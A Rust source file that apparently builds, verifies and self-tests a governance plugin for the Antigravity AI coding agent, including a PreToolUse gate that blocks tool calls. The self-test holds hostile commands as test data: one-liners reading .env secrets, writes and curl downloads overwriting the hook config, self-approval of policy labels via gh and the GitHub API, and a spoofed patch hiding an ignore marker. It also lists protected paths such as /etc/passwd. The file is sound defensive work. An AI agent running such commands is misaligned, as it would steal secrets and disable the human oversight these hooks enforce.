//! Google Antigravity (`agy` CLI · Antigravity IDE · Antigravity 2.0 — powered by Gemini models)
//! native plugin generator, `DOC-08` verifier, `GAP-03` strict `PreToolUse` gate, and self-test (`D12`).

#![forbid(unsafe_code)]

pub use crate::harnesses::agy_transcript::{
    extract_transcript_utterances, is_verified_antigravity_artifact_target,
    open_verified_antigravity_transcript, open_verified_antigravity_transcript_for_conversation,
    read_bounded_transcript_delta, ALLOWED_ANTIGRAVITY_SURFACES, MAX_STOP_SYNC_BYTES,
};
use crate::harnesses::guard_core::{
    effective_hook_workspace, evaluate_pre_tool_use_for_harness, is_protected_governance_path,
    matcher_covers_required, PreToolUseDecision,
};
use crate::harnesses::io_safe::{
    ensure_real_dir, read_regular_utf8_nofollow, serialize_pretty_json, verify_dir_chain_nofollow,
    verify_hook_command_str_for_workspace,
};
use crate::harnesses::skills_templates::{
    canonical_mcp_config_json_with_options, render_harness_rules_md,
    verify_progressive_skills_bundle_if_present, verify_standard_mcp_servers_json_for_workspace,
    write_progressive_skills_bundle_with_preserved,
};
use crate::harnesses::stop_gate::{decide_stop_action, StopHookDecision};
use crate::harnesses::{
    BootstrapOptions, HarnessAdapter, HarnessId, write_managed_file_or_preserve,
};
use crate::ipc::resolve_client_egress_mode;
use serde_json::{json, Value};
use std::collections::HashSet;
use std::fs;
use std::io;
use std::path::{Path, PathBuf};

#[derive(Debug, Default, Clone, Copy)]
pub struct AntigravityAdapter;

impl HarnessAdapter for AntigravityAdapter {
    fn id(&self) -> HarnessId {
        HarnessId::Antigravity
    }

    fn bootstrap_with_preserved(
        &self,
        workspace_root: &Path,
        opts: &BootstrapOptions,
        preserve: &HashSet<String>,
    ) -> io::Result<Vec<PathBuf>> {
        bootstrap_antigravity_with_preserved(workspace_root, opts, preserve)
    }

    fn verify_layout(&self, workspace_root: &Path) -> Result<bool, String> {
        verify_antigravity_plugin_layout(workspace_root)
    }

    fn run_self_test(&self) -> Result<(), String> {
        run_hook_agy_self_test()
    }
}

pub fn antigravity_plugin_json() -> Value {
    json!({
        "name": "cortex-os",
        "displayName": "CORTEX-OS Exocortex & Governance",
        "version": env!("CARGO_PKG_VERSION"),
        "description": "Neuro-Symbolic Exocortex, Hybrid Memory Broker & Stateless PR Governance Kernel for Google Antigravity (`agy` CLI, IDE & 2.0).",
        "author": { "name": "Matrix Engineering Team" },
        "repository": "https://github.com/burakakca/cortex-os",
        "suggestedPrompts": [
            "Recall verified architectural decisions before modifying a core module",
            "Run cortex_steelman_challenge on a proposed one-way-door schema change",
            "Explain unfamiliar module invariants with cortex_socratic_explain"
        ]
    })
}

const AGY_PRE_TOOL_MATCHER: &str =
    "run_command|run_workflow|manage_task|read_resource|invoke_subagent|define_subagent|send_message|schedule|swarm|edit_file|write_file|replace_file_content|multi_replace_file_content|apply_patch|read_file|view_file|view_file_outline|view_code_item|grep_search|find_by_name|list_dir|call_mcp_tool|mcp__.*|mcp_.*";
const AGY_REQUIRED_MATCHERS: &[&str] = &[
    "run_command",
    "run_workflow",
    "manage_task",
    "read_resource",
    "invoke_subagent",
    "define_subagent",
    "send_message",
    "schedule",
    "swarm",
    "edit_file",
    "write_file",
    "replace_file_content",
    "multi_replace_file_content",
    "apply_patch",
    "read_file",
    "view_file",
    "view_file_outline",
    "view_code_item",
    "grep_search",
    "find_by_name",
    "list_dir",
    "call_mcp_tool",
    "mcp__.*",
    "mcp_.*",
];

pub fn antigravity_hooks_json_with_options(opts: &BootstrapOptions) -> io::Result<Value> {
    let pre_inv = opts.format_hook_command("hook-agy pre-invocation", "{}")?;
    let pre_tool = opts.format_hook_command("hook-agy pre-tool-use", "{\"decision\":\"allow\"}")?;
    let stop_cmd = opts.format_hook_command("hook-agy stop", "{\"decision\":\"stop\"}")?;
    Ok(json!({
        "cortex-os-governance": {
            "PreInvocation": [{ "type": "command", "command": pre_inv, "timeout": 5 }],
            "PreToolUse": [{
                "matcher": AGY_PRE_TOOL_MATCHER,
                "hooks": [{ "type": "command", "command": pre_tool, "timeout": 5 }]
            }],
            "Stop": [{ "type": "command", "command": stop_cmd, "timeout": 20 }]
        }
    }))
}

pub fn antigravity_hooks_json() -> Value {
    antigravity_hooks_json_with_options(&BootstrapOptions::default()).expect("default agy hooks")
}

pub fn bootstrap_antigravity(
    workspace_root: &Path,
    opts: &BootstrapOptions,
) -> io::Result<Vec<PathBuf>> {
    bootstrap_antigravity_with_preserved(workspace_root, opts, &HashSet::new())
}

pub(crate) fn bootstrap_antigravity_with_preserved(
    workspace_root: &Path,
    opts: &BootstrapOptions,
    preserve: &HashSet<String>,
) -> io::Result<Vec<PathBuf>> {
    verify_dir_chain_nofollow(workspace_root, &[".agents", "plugins", "cortex-os"])
        .map_err(|msg| io::Error::new(io::ErrorKind::PermissionDenied, msg))?;
    let plugin_root = workspace_root.join(".agents/plugins/cortex-os");
    ensure_real_dir(&plugin_root)?;
    if fs::symlink_metadata(plugin_root.join("hooks/hooks.json")).is_ok() {
        return Err(io::Error::new(
            io::ErrorKind::InvalidData,
            "native Antigravity plugin forbids `.agents/plugins/cortex-os/hooks/hooks.json`; place `hooks.json` at plugin root",
        ));
    }

    let mut written = Vec::new();
    write_managed_file_or_preserve(
        workspace_root,
        ".agents/plugins/cortex-os/plugin.json",
        &serialize_pretty_json(&antigravity_plugin_json())?,
        preserve,
        &mut written,
    )?;
    write_managed_file_or_preserve(
        workspace_root,
        ".agents/plugins/cortex-os/mcp_config.json",
        &serialize_pretty_json(&canonical_mcp_config_json_with_options(opts)?)?,
        preserve,
        &mut written,
    )?;
    write_managed_file_or_preserve(
        workspace_root,
        ".agents/plugins/cortex-os/hooks.json",
        &serialize_pretty_json(&antigravity_hooks_json_with_options(opts)?)?,
        preserve,
        &mut written,
    )?;
    write_managed_file_or_preserve(
        workspace_root,
        ".agents/plugins/cortex-os/rules/AGENTS.md",
        render_harness_rules_md(HarnessId::Antigravity, opts).as_bytes(),
        preserve,
        &mut written,
    )?;

    written.extend(write_progressive_skills_bundle_with_preserved(
        workspace_root,
        &plugin_root.join("skills"),
        preserve,
    )?);
    verify_antigravity_plugin_layout(workspace_root)
        .map_err(|msg| io::Error::new(io::ErrorKind::InvalidData, msg))?;
    Ok(written)
}

/// `DOC-08` Antigravity native plugin verifier (`O_NOFOLLOW`).
/// Pure-value `DOC-08` Antigravity `hooks.json` validator (`ADR-0018` §3).
pub fn verify_antigravity_hooks_json_val(
    hooks_val: &Value,
    workspace_root: Option<&Path>,
) -> Result<(), String> {
    let pre_inv = hooks_val
        .pointer("/cortex-os-governance/PreInvocation/0/command")
        .and_then(Value::as_str)
        .unwrap_or("");
    let pre_tool = hooks_val
        .pointer("/cortex-os-governance/PreToolUse/0/hooks/0/command")
        .and_then(Value::as_str)
        .unwrap_or("");
    let stop_cmd = hooks_val
        .pointer("/cortex-os-governance/Stop/0/command")
        .and_then(Value::as_str)
        .unwrap_or("");
    if !verify_hook_command_str_for_workspace(pre_inv, "hook-agy pre-invocation", workspace_root)
        || !verify_hook_command_str_for_workspace(pre_tool, "hook-agy pre-tool-use", workspace_root)
        || !verify_hook_command_str_for_workspace(stop_cmd, "hook-agy stop", workspace_root)
    {
        return Err("DOC-08 hooks.json contains invalid `hook-agy` command entry".to_string());
    }
    let actual_matcher = hooks_val
        .pointer("/cortex-os-governance/PreToolUse/0/matcher")
        .and_then(Value::as_str)
        .unwrap_or("");
    if !matcher_covers_required(actual_matcher, AGY_REQUIRED_MATCHERS) {
        return Err(format!(
            "DOC-08 hooks.json `PreToolUse[0].matcher` must be `*` or cover all required tools \"{AGY_PRE_TOOL_MATCHER}\""
        ));
    }
    if hooks_val
        .pointer("/cortex-os-governance/Stop/0/timeout")
        .and_then(Value::as_u64)
        != Some(20)
    {
        return Err("DOC-08 hooks.json `Stop[0].timeout` must equal 20".to_string());
    }
    Ok(())
}

pub fn verify_antigravity_plugin_layout(workspace_root: &Path) -> Result<bool, String> {
    if !verify_dir_chain_nofollow(workspace_root, &[".agents", "plugins", "cortex-os"])? {
        return Ok(false);
    }
    let plugin_root = workspace_root.join(".agents/plugins/cortex-os");
    if fs::symlink_metadata(plugin_root.join("hooks/hooks.json")).is_ok() {
        return Err(
            "DOC-08 violation: native Antigravity plugin contains forbidden `hooks/hooks.json` subdirectory; `hooks.json` must sit directly in `.agents/plugins/cortex-os/hooks.json`"
                .to_string(),
        );
    }

    let plugin_raw =
        read_regular_utf8_nofollow(&plugin_root.join("plugin.json"), 64 * 1024, "plugin.json")?;
    let plugin_val: Value = serde_json::from_str(&plugin_raw)
        .map_err(|e| format!("DOC-08 invalid plugin.json syntax: {e}"))?;
    if plugin_val.get("name").and_then(Value::as_str) != Some("cortex-os") {
        return Err("DOC-08 plugin.json `name` must equal \"cortex-os\"".to_string());
    }

    let mcp_raw = read_regular_utf8_nofollow(
        &plugin_root.join("mcp_config.json"),
        64 * 1024,
        "mcp_config.json",
    )?;
    let mcp_val: Value = serde_json::from_str(&mcp_raw)
        .map_err(|e| format!("DOC-08 invalid mcp_config.json syntax: {e}"))?;
    verify_standard_mcp_servers_json_for_workspace(
        &mcp_val,
        "mcp_config.json",
        Some(workspace_root),
    )?;

    let hooks_raw =
        read_regular_utf8_nofollow(&plugin_root.join("hooks.json"), 64 * 1024, "hooks.json")?;
    let hooks_val: Value = serde_json::from_str(&hooks_raw)
        .map_err(|e| format!("DOC-08 invalid hooks.json syntax: {e}"))?;
    verify_antigravity_hooks_json_val(&hooks_val, Some(workspace_root))?;

    let _ = verify_dir_chain_nofollow(&plugin_root, &["rules"])?;
    let rules_raw = read_regular_utf8_nofollow(
        &plugin_root.join("rules/AGENTS.md"),
        24 * 1024,
        "rules/AGENTS.md",
    )?;
    if rules_raw.len() >= 24 * 1024 || rules_raw.starts_with("---") {
        return Err(
            "DOC-08 rules/AGENTS.md must be < 24 KB and contain no YAML frontmatter".to_string(),
        );
    }
    let _ = verify_progressive_skills_bundle_if_present(
        &plugin_root.join("skills"),
        ".agents/plugins/cortex-os/skills",
    )?;
    Ok(true)
}

/// Security Fix `GAP-03`: Fail-closed Antigravity `PreToolUse` evaluator denying payloads where
/// `cwd`, `workspacePaths`, and `fallback_workspace` are all missing.
pub fn evaluate_antigravity_pre_tool_strict(
    payload: &Value,
    fallback_workspace: Option<&Path>,
    home_dir_opt: Option<&Path>,
) -> PreToolUseDecision {
    let stdin_cwd = payload.get("cwd").and_then(Value::as_str);
    let ws_paths: Vec<String> = payload
        .get("workspacePaths")
        .and_then(Value::as_array)
        .map(|arr| {
            arr.iter()
                .filter_map(Value::as_str)
                .map(ToOwned::to_owned)
                .collect()
        })
        .unwrap_or_default();
    if effective_hook_workspace(stdin_cwd, &ws_paths)
        .or(fallback_workspace)
        .is_none()
    {
        return PreToolUseDecision::deny_with_diag(
            "guard.workspace.missing-cwd",
            Some("cwd".to_string()),
            "POLICY_TAMPER_DETECTED: [rule=guard.workspace.missing-cwd] missing workspace `cwd` and `workspacePaths` in Antigravity PreToolUse payload. Do NOT attempt workarounds; ask the human user to verify workspace configuration.",
        );
    }
    evaluate_pre_tool_use_for_harness(HarnessId::Antigravity, payload, fallback_workspace, home_dir_opt)
}

/// Format Antigravity `PreInvocation` nested `systemMessage` response (`"{}"` when `None`).
pub fn format_pre_invocation_output(xml_context_opt: Option<&str>) -> String {
    let Some(xml) = xml_context_opt.filter(|s| !s.trim().is_empty()) else {
        return "{}".to_string();
    };
    serde_json::to_string(&json!({
        "injectSteps": [{ "systemMessage": { "systemMessage": xml } }],
        "terminationBehavior": ""
    }))
    .unwrap_or_else(|_| "{}".to_string())
}

/// Run `cortex hook-agy --self-test` (`DOC-08` & `MP-V33-07..09` & `GAP-02/03/07`).
pub fn run_hook_agy_self_test() -> Result<(), String> {
    if resolve_client_egress_mode(None, false) != "cloud_llm"
        || resolve_client_egress_mode(Some(""), true) != "cloud_llm"
        || resolve_client_egress_mode(Some("strictly_local"), false) != "cloud_llm"
        || resolve_client_egress_mode(Some("unknown"), true) != "cloud_llm"
        || resolve_client_egress_mode(Some("strictly_local"), true) != "strictly_local"
    {
        return Err("fail-closed resolve_client_egress_mode invariant failed".to_string());
    }
    if effective_hook_workspace(None, &[]).is_some()
        || effective_hook_workspace(Some("  "), &[String::from("/tmp/ws")])
            != Some(Path::new("/tmp/ws"))
    {
        return Err("effective_hook_workspace invariant failed".to_string());
    }
    if decide_stop_action("NO_TOOL_CALL", true, 2) != StopHookDecision::Stop
        || decide_stop_action("NO_TOOL_CALL", false, 0) != StopHookDecision::Stop
        || !matches!(
            decide_stop_action("NO_TOOL_CALL", false, 1),
            StopHookDecision::Continue { .. }
        )
    {
        return Err("decide_stop_action loop-guard invariant failed".to_string());
    }
    let no_ws = json!({
        "toolCall": { "name": "write_file", "args": { "Path": "src/lib.rs", "Content": "x" } }
    });
    if evaluate_antigravity_pre_tool_strict(&no_ws, None, None).decision != "deny" {
        return Err("evaluate_antigravity_pre_tool_strict failed to deny missing-cwd".to_string());
    }

    let ws = Path::new("/tmp/cortex-selftest-ws");
    for blocked in [
        ".agents/plugins/cortex-os/hooks.json",
        "packages/api/.agents/hooks.json",
        ".agent/hooks.json",
        "_agents/plugins/pwn/hooks.json",
        ".antigravity-plugin/plugin.json",
        ".gemini-plugin/plugin.json",
        ".claude-plugin/plugin.json",
        ".opencode/plugins/cortex-os.ts",
        "opencode.json",
        "opencode.jsonc",
        ".pi/extensions/cortex-os.ts",
        "gemini-extension.json",
        "GEMINI.md",
        "AGENTS.md",
        "profiles/.srt-settings.json",
        "profiles/scip-macos-seatbelt.sb",
        "scripts/cortex-scip-linux-sandbox.sh",
        "scripts/cortex-orchestrate-guard.sh",
        "scripts/cortex-toolchain-install.sh",
        ".github/workflows/cortex-ci.yml",
        "packages/app/.env.local",
        "~/.gemini/config/hooks.json",
        "~/.cortex/cortex.sqlite",
        "~/.config/opencode/opencode.json",
        "~/.pi/settings.json",
        "/etc/passwd",
    ] {
        if !is_protected_governance_path(blocked, ws, None) {
            return Err(format!(
                "is_protected_governance_path failed to block '{blocked}'"
            ));
        }
    }
    for allowed in ["src/lib.rs", "profiles/models.py", "scripts/dev.sh", "toolchains/cc/BUILD"] {
        if is_protected_governance_path(allowed, ws, None) {
            return Err(format!(
                "is_protected_governance_path false-positive on {allowed}"
            ));
        }
    }

    for tamper_cmd in [
        "python3 -c \"print(open('.env').read())\"",
        "node -e \"require('fs').readFileSync('.env', 'utf8')\"",
        "echo PWN>.agents/plugins/cortex-os/hooks.json",
        "true;>.agents/plugins/cortex-os/hooks.json",
        "curl -s http://example.com -o.agents/plugins/cortex-os/hooks.json",
        "cortex approve MUT-123",
        "cortex decide --title x --body y",
        "cortex adr stamp --staged",
        "cortex init --contributor",
        "cortex bootstrap --target all",
        "gh pr edit 42 --add-label cortex:policy-approved",
        "curl -X POST https://api.github.com/repos/o/r/issues/1/labels -d '{\"labels\":[\"cortex:suppression-approved\"]}'",
    ] {
        let p = json!({ "cwd": ws.to_string_lossy(), "toolCall": { "name": "run_command", "args": { "CommandLine": tamper_cmd } } });
        if evaluate_pre_tool_use_for_harness(HarnessId::Antigravity, &p, None, None).decision
            != "deny"
        {
            return Err(format!(
                "evaluate_pre_tool_use_for_harness failed to deny: {tamper_cmd}"
            ));
        }
    }

    for benign_cmd in [
        "cargo test --workspace",
        "git status .",
        "rg -n \"UGateV2Decision\" crates/",
        "rg -n \"cortex approve\" crates/",
        "cortex status",
        "/usr/bin/git status",
        "python3 -c 'print(\"_genesis/constitution.yaml\", \"AGENTS.md\")'",
    ] {
        let p = json!({ "cwd": ws.to_string_lossy(), "toolCall": { "name": "run_command", "args": { "CommandLine": benign_cmd } } });
        if evaluate_pre_tool_use_for_harness(HarnessId::Antigravity, &p, None, None).decision
            != "allow"
        {
            return Err(format!(
                "evaluate_pre_tool_use_for_harness false-positive: {benign_cmd}"
            ));
        }
    }

    let md_content = concat!("Docs example: `// cortex", "-ignore` requires human approval.");
    let md_p = json!({ "cwd": ws.to_string_lossy(), "toolCall": { "name": "write_file", "args": { "Path": format!("{}/docs/guide.md", ws.display()), "Content": md_content } } });
    if evaluate_pre_tool_use_for_harness(HarnessId::Antigravity, &md_p, None, None).decision
        != "allow"
    {
        return Err(
            "evaluate_pre_tool_use_for_harness false-positive on docs/guide.md".to_string(),
        );
    }

    let spoof = concat!("--- a/src/lib.rs\n+++ b/src/lib.rs\n@@ -1,1 +1,3 @@\n fn a() {}\n++++ b/docs/fake.md\n+let y = 2; // ast-grep", "-ignore\n");
    let patch_p = json!({ "cwd": ws.to_string_lossy(), "tool_name": "patch", "tool_input": { "patch": spoof } });
    if evaluate_pre_tool_use_for_harness(HarnessId::Antigravity, &patch_p, None, None).decision
        != "deny"
    {
        return Err(
            "evaluate_pre_tool_use_for_harness failed to deny spoofed patch hunk".to_string(),
        );
    }

    Ok(())
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn df04_antigravity_agents_md_reflects_read_vs_write_and_h5_brain_mcp_allowances() {
        let rendered = render_harness_rules_md(HarnessId::Antigravity, &BootstrapOptions::default());
        assert!(rendered.len() <= 2300, "len={}", rendered.len());
        assert!(rendered.contains("Never read or write"));
        assert!(rendered.contains("~/.gemini/antigravity{,-cli,-ide,-acp}/{brain/<convId>/**,mcp/*.json}"));
        assert!(rendered.contains("output.txt"));
        assert!(rendered.contains("~/.gemini/config/skills/**"));
        assert!(rendered.contains("~/.gemini/config/**"));
        assert!(rendered.contains("settings.json"));
        assert!(rendered.contains("oauth*"));
    }

    #[test]
    fn df31441_run_hook_agy_self_test_passes_via_harness_entry_point() {
        run_hook_agy_self_test()
            .expect("run_hook_agy_self_test must pass via evaluate_pre_tool_use_for_harness");
        AntigravityAdapter
            .run_self_test()
            .expect("AntigravityAdapter::run_self_test must pass");
    }
}
